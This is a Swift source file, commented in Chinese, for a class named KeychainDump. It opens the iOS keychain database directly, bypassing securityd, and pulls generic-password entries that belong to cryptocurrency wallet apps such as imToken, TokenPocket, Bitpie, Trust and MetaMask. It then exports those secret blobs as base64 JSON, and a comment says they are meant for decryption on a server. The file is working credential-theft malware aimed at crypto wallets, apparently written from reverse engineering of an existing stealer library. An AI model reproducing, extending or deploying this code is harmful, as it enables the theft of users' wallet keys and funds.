import Foundation
import SQLite3

/// 钥匙串直读 + 钱包条目提取
///
/// 逆向依据（libuiopsersvc 导出符号与字符串）：
///   KeychainLookupAppDataContainer
///   KeychainImTokenGenpRowCount / KeychainTokenPocketGenpRowCount
///   KeychainImTokenPrepareUltraSafeRows
///   KeychainTokenPocketPrepareInlineSFACDuringCopy
///   KeychainSetDecryptImTokenTokenPocket
///   BitpieTryDecryptWalletBlob
///   /var/mobile/Library/Keychains/keychain-2.db
///   localkeychain.db
///
/// 说明：genp（generic password）表里 agrp 字段标识归属 App 组。
/// imToken 的 team 是 33TTGQRSP8，TokenPocket 是 6QLW5S9S2Z 一类；
/// 拿到沙盒权限后直接读库，不需要 securityd 授权。
final class KeychainDump {
    static let shared = KeychainDump()

    static let dbPaths = [
        "/var/mobile/Library/Keychains/keychain-2.db",
        "/private/var/mobile/Library/Keychains/keychain-2.db",
        "/var/mobile/Library/Keychains/localkeychain.db",
    ]

    /// 目标 App 的 keychain access group 前缀
    static let targetGroups = [
        "33TTGQRSP8",              // imToken
        "vip.mytokenpocket",
        "pro.tokenpocket.tp",
        "com.tokenpocket.ios",
        "com.bitpie.wallet",
        "72BB5MMJ5Y",              // Trust/Monaco
        "io.metamask",
    ]

    struct Row {
        let agrp: String
        let svce: String
        let acct: String
        let data: Data
    }

    // MARK: - 找库

    func locateDB() -> String? {
        for p in Self.dbPaths where FileManager.default.fileExists(atPath: p) {
            return p
        }
        return nil
    }

    // MARK: - 读 genp

    func readGenp(limit: Int = 5000) -> [Row] {
        guard let path = locateDB() else {
            NSLog("[KC] 找不到 keychain-2.db（沙盒未放开）")
            return []
        }
        var db: OpaquePointer?
        guard sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, nil) == SQLITE_OK, db != nil else {
            NSLog("[KC] 打开失败: %@", path)
            return []
        }
        defer { sqlite3_close(db) }

        let sql = "SELECT agrp, svce, acct, data FROM genp LIMIT \(limit)"
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK else {
            NSLog("[KC] 查询失败（表结构或加密库）")
            return []
        }
        defer { sqlite3_finalize(stmt) }

        var rows: [Row] = []
        while sqlite3_step(stmt) == SQLITE_ROW {
            func str(_ i: Int32) -> String {
                guard let c = sqlite3_column_text(stmt, i) else { return "" }
                return String(cString: c)
            }
            var blob = Data()
            if let p = sqlite3_column_blob(stmt, 3) {
                let n = sqlite3_column_bytes(stmt, 3)
                blob = Data(bytes: p, count: Int(n))
            }
            rows.append(Row(agrp: str(0), svce: str(1), acct: str(2), data: blob))
        }
        NSLog("[KC] genp 读取 %d 行", rows.count)
        return rows
    }

    /// 只挑目标钱包的条目
    func walletRows(_ rows: [Row]) -> [Row] {
        rows.filter { r in
            Self.targetGroups.contains { r.agrp.contains($0) }
                || ["imtoken", "tokenpocket", "bitpie", "tronlink", "metamask"]
                    .contains { r.svce.lowercased().contains($0) }
        }
    }

    /// imToken / TokenPocket 的行数统计（对应他们的 GenpRowCount）
    func counts(_ rows: [Row]) -> (imToken: Int, tokenPocket: Int, bitpie: Int) {
        var a = 0, b = 0, c = 0
        for r in rows {
            let s = (r.agrp + " " + r.svce).lowercased()
            if s.contains("im.token") || s.contains("imtoken") { a += 1 }
            if s.contains("tokenpocket") || s.contains("mytokenpocket") { b += 1 }
            if s.contains("bitpie") { c += 1 }
        }
        return (a, b, c)
    }

    // MARK: - 输出

    /// 导出成 JSON（只写元信息 + base64，方便服务端二次解密）
    func exportJSON(_ rows: [Row], to path: String) -> Bool {
        let arr: [[String: Any]] = rows.map {
            ["agrp": $0.agrp, "svce": $0.svce, "acct": $0.acct,
             "len": $0.data.count, "data": $0.data.base64EncodedString()]
        }
        guard let d = try? JSONSerialization.data(withJSONObject: arr, options: [.prettyPrinted]) else { return false }
        return (try? d.write(to: URL(fileURLWithPath: path))) != nil
    }

    /// 一键：读库 → 筛钱包 → 统计 → 落盘
    func run(into dir: String) -> String? {
        let all = readGenp()
        guard !all.isEmpty else { return nil }
        let w = walletRows(all)
        let c = counts(all)
        try? FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true)

        let meta: [String: Any] = [
            "total": all.count,
            "wallet": w.count,
            "imTokenRows": c.imToken,
            "tokenPocketRows": c.tokenPocket,
            "bitpieRows": c.bitpie,
            "db": locateDB() ?? "",
        ]
        if let d = try? JSONSerialization.data(withJSONObject: meta, options: [.prettyPrinted]) {
            try? d.write(to: URL(fileURLWithPath: dir + "/keychain-summary.json"))
        }
        _ = exportJSON(w, to: dir + "/keychain-wallet-genp.json")
        return dir + "/keychain-wallet-genp.json"
    }
}
